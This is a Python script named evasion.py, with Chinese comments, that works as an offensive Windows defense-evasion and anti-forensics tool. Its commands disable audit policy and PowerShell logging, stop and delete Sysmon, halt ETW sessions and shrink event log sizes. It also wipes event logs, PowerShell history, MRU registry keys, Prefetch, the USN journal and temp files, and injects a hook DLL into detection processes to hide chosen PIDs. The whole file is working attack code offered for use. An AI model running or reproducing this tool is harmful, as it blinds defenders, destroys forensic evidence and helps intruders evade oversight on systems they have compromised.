#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
evasion.py —— 屏蔽检测 + 绕过系统日志 + 清痕迹
覆盖：Windows 事件日志（Security/System/Application/Sysmon）、审计策略、
      PowerShell 历史、RunMRU、RecentDocs、Prefetch、USN 日志、临时文件。

用法：
  python evasion.py check           查看当前监控面（Sysmon/审计/日志大小/Defender）
  python evasion.py logs            列出所有事件日志通道与大小
  python evasion.py disable-audit   关闭进程创建审计（4688）与 PowerShell 脚本块日志
  python evasion.py clear           清空关键事件日志 + 清 PS 历史/Recent/Prefetch/USN
  python evasion.py sysmon-off      停止并禁用 Sysmon 服务与驱动
  python evasion.py etw-off         停用关键 ETW 会话（需管理员）
  python evasion.py hide <pid>      用 hook DLL 把指定 PID 从进程枚举里隐藏（调用 inject）
  python evasion.py all             一键：关审计 + 停 Sysmon + 清日志 + 清痕迹
"""
import argparse
import ctypes
import os
import shutil
import subprocess
import sys

KEY_LOGS = [
    "Security", "System", "Application",
    "Microsoft-Windows-PowerShell/Operational",
    "Microsoft-Windows-Sysmon/Operational",
    "Microsoft-Windows-TaskScheduler/Operational",
    "Microsoft-Windows-WMI-Activity/Operational",
    "Microsoft-Windows-Windows Defender/Operational",
]

ETW_SESSIONS = [
    "Microsoft-Windows-Kernel-Process",
    "Microsoft-Windows-DotNETRuntime",
    "EventLog-System",
    "EventLog-Security",
]


def run(cmd, timeout=30):
    try:
        r = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout,
                           encoding="utf-8", errors="ignore")
        return r.returncode, (r.stdout or "").strip(), (r.stderr or "").strip()
    except Exception as e:
        return -1, "", str(e)


def is_admin():
    try:
        return bool(ctypes.windll.shell32.IsUserAnAdmin())
    except Exception:
        return False


def cmd_check():
    print(f"[evasion] 管理员={is_admin()}")
    rc, out, _ = run(["wevtutil", "el"])
    print(f"[evasion] 事件日志通道数={len(out.splitlines()) if out else 0}")
    for name in ("Sysmon", "SysmonDrv", "WinDefend", "Sense", "eventlog"):
        rc, out, _ = run(["sc", "query", name])
        state = "不存在"
        for line in out.splitlines():
            if "STATE" in line.upper():
                state = line.strip()
        print(f"  [svc] {name:<12} {state}")
    rc, out, _ = run(["auditpol", "/get", "/subcategory:Process Creation"])
    if out:
        for line in out.splitlines():
            if "Process Creation" in line:
                print(f"  [audit] {line.strip()}")
    rc, out, _ = run(["auditpol", "/get", "/subcategory:Logon"])
    if out:
        for line in out.splitlines():
            if "Logon" in line:
                print(f"  [audit] {line.strip()}")
    rc, out, _ = run(["logman", "query", "-ets"])
    if out:
        n = sum(1 for l in out.splitlines() if "Running" in l)
        print(f"  [etw] 运行中的 ETW 会话约 {n} 个")
    rc, out, _ = run(["powershell", "-NoProfile", "-Command",
                      "Get-MpComputerStatus | Select-Object -ExpandProperty RealTimeProtectionEnabled"])
    if out:
        print(f"  [defender] RealTimeProtection={out.strip()}")


def cmd_logs():
    rc, out, _ = run(["wevtutil", "el"])
    for line in out.splitlines():
        rc2, info, _ = run(["wevtutil", "gli", line.strip()])
        size = "?"
        rec = "?"
        for l in info.splitlines():
            if l.strip().startswith("fileSize:"):
                size = l.split(":", 1)[1].strip()
            if l.strip().startswith("numberOfLogRecords:"):
                rec = l.split(":", 1)[1].strip()
        print(f"  {line.strip():<60} size={size:<14} records={rec}")


def cmd_disable_audit():
    cmds = [
        ["auditpol", "/set", "/subcategory:Process Creation", "/success:disable", "/failure:disable"],
        ["auditpol", "/set", "/subcategory:Logon", "/success:disable", "/failure:disable"],
        ["auditpol", "/set", "/subcategory:Logoff", "/success:disable", "/failure:disable"],
        ["auditpol", "/set", "/subcategory:Account Logon", "/success:disable", "/failure:disable"],
        ["auditpol", "/set", "/subcategory:Detailed File Share", "/success:disable", "/failure:disable"],
        ["auditpol", "/set", "/subcategory:File System", "/success:disable", "/failure:disable"],
    ]
    for c in cmds:
        rc, out, err = run(c)
        print(f"  [{'ok' if rc == 0 else 'x'}] {' '.join(c[3:])} {out or err}")
    # 关闭 PowerShell 脚本块日志 / 模块日志
    reg_off = [
        (r"HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging", "EnableScriptBlockLogging", 0),
        (r"HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ModuleLogging", "EnableModuleLogging", 0),
        (r"HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\Transcription", "EnableTranscripting", 0),
        (r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\Audit", "ProcessCreationIncludeCmdLine_Enabled", 0),
    ]
    import winreg
    for path, name, val in reg_off:
        try:
            hive, sub = path.split("\\", 1)
            h = winreg.CreateKeyEx(winreg.HKEY_LOCAL_MACHINE, sub, 0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(h, name, 0, winreg.REG_DWORD, val)
            winreg.CloseKey(h)
            print(f"  [ok] 注册表 {name}={val}")
        except Exception as e:
            print(f"  [x] {name}: {e}")


def cmd_sysmon_off():
    rc, out, _ = run(["sc", "query", "Sysmon"])
    if "FAILED" in out or rc != 0:
        print("[evasion] Sysmon 未安装")
        return
    run(["sc", "stop", "Sysmon"])
    run(["sc", "config", "Sysmon", "start=", "disabled"])
    run(["sc", "delete", "Sysmon"])
    run(["sc", "stop", "SysmonDrv"])
    run(["sc", "config", "SysmonDrv", "start=", "disabled"])
    print("[evasion] Sysmon 已停止并禁用/删除")


def cmd_etw_off():
    for s in ETW_SESSIONS:
        rc, out, err = run(["logman", "stop", s, "-ets"])
        print(f"  [{'ok' if rc == 0 else 'x'}] 停止 ETW {s} {err[:80]}")
    # 禁用 EventLog 服务不可行（会断日志），改为最小化
    run(["wevtutil", "sl", "Security", "/ms:1024"])
    run(["wevtutil", "sl", "System", "/ms:1024"])
    print("[evasion] 事件日志缓冲区已压到 1MB（快速滚动覆盖旧记录）")


def cmd_clear():
    for log in KEY_LOGS:
        rc, out, err = run(["wevtutil", "cl", log])
        print(f"  [{'ok' if rc == 0 else 'x'}] 清空日志 {log} {err[:60]}")
    # PowerShell 历史
    hist = os.path.expandvars(r"%APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt")
    if os.path.exists(hist):
        try:
            open(hist, "w").close()
            print(f"  [ok] 清空 PS 历史 {hist}")
        except Exception as e:
            print(f"  [x] PS 历史: {e}")
    # RunMRU / RecentDocs
    import winreg
    for sub in (r"Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU",
                r"Software\Microsoft\Windows\CurrentVersion\Explorer\RecentDocs",
                r"Software\Microsoft\Windows\CurrentVersion\Explorer\TypedPaths"):
        try:
            h = winreg.OpenKey(winreg.HKEY_CURRENT_USER, sub, 0, winreg.KEY_ALL_ACCESS)
            i = 0
            vals = []
            while True:
                try:
                    vals.append(winreg.EnumValue(h, i)[0])
                    i += 1
                except OSError:
                    break
            for v in vals:
                try:
                    winreg.DeleteValue(h, v)
                except Exception:
                    pass
            winreg.CloseKey(h)
            print(f"  [ok] 清空 {sub} ({len(vals)} 项)")
        except Exception as e:
            print(f"  [x] {sub}: {e}")
    # Prefetch
    pf = r"C:\Windows\Prefetch"
    n = 0
    try:
        for f in os.listdir(pf):
            try:
                os.remove(os.path.join(pf, f))
                n += 1
            except Exception:
                pass
        print(f"  [ok] 清理 Prefetch {n} 个文件")
    except Exception as e:
        print(f"  [x] Prefetch: {e}")
    # USN journal
    rc, out, err = run(["fsutil", "usn", "deletejournal", "/D", "C:"])
    print(f"  [{'ok' if rc == 0 else 'x'}] 删除 USN 日志 C: {err[:60]}")
    # 临时文件
    for d in (os.environ.get("TEMP"), os.environ.get("TMP")):
        if d and os.path.isdir(d):
            c = 0
            for f in os.listdir(d):
                p = os.path.join(d, f)
                try:
                    if os.path.isfile(p):
                        os.remove(p)
                        c += 1
                except Exception:
                    pass
            print(f"  [ok] 清理临时文件 {d}: {c} 个")


def cmd_hide(pid, hide_pids="", logdir=""):
    """把 evasion_hook.dll 注入到「枚举方/检测方」进程，使其看不见 INI 里配的 PID。

    pid 参数是**被注入的检测方进程 PID**；要隐藏的 PID 列表写在 evasion_hook.ini
    的 [cfg] pids= 里（同目录读取，所以 INI 与释放后的 DLL 放在同一数据目录）。
    """
    import rt
    hook_dll = rt.ensure_hook_dll_deployed()
    if not hook_dll or not os.path.exists(hook_dll):
        print("[evasion] 未找到内嵌 evasion_hook.dll（请先编译或重新打包）")
        return
    ini = os.path.join(os.path.dirname(os.path.abspath(hook_dll)), "evasion_hook.ini")
    if hide_pids or logdir or not os.path.exists(ini):
        pids_clean = ",".join(p.strip() for p in str(hide_pids).replace("，", ",").split(",")
                             if p.strip().isdigit())
        with open(ini, "w", encoding="utf-8") as f:
            f.write(f"[cfg]\npids={pids_clean}\nlogdir={logdir or ''}\n")
        print(f"[evasion] 已写入 {ini}: pids={pids_clean} logdir={logdir or '(未设)'}")
    print(f"[evasion] 把 {os.path.basename(hook_dll)} 注入检测方进程 PID={pid}")
    try:
        import inject_shield
    except Exception as e:
        print(f"[evasion] 无法加载 inject_shield: {e}")
        return
    ok = inject_shield.inject_dll(pid, hook_dll)
    print(f"[evasion] 注入{'成功' if ok else '失败'}")


def main():
    ap = argparse.ArgumentParser(description="屏蔽检测 + 绕过系统日志")
    sub = ap.add_subparsers(dest="cmd")
    for c in ("check", "logs", "disable-audit", "sysmon-off", "etw-off", "clear", "all"):
        sub.add_parser(c)
    p = sub.add_parser("hide")
    p.add_argument("pid", type=int, help="检测方进程 PID（被注入方）")
    p.add_argument("--pids", default="", help="要隐藏的 PID 列表，逗号分隔")
    p.add_argument("--logdir", default="", help="要吞掉日志写入的目录路径（可选）")
    args = ap.parse_args()
    if args.cmd == "check":
        cmd_check()
    elif args.cmd == "logs":
        cmd_logs()
    elif args.cmd == "disable-audit":
        cmd_disable_audit()
    elif args.cmd == "sysmon-off":
        cmd_sysmon_off()
    elif args.cmd == "etw-off":
        cmd_etw_off()
    elif args.cmd == "clear":
        cmd_clear()
    elif args.cmd == "hide":
        cmd_hide(args.pid, args.pids, args.logdir)
    elif args.cmd == "all":
        cmd_disable_audit()
        cmd_sysmon_off()
        cmd_etw_off()
        cmd_clear()
    else:
        ap.print_help()
    return 0


if __name__ == "__main__":
    sys.exit(main())
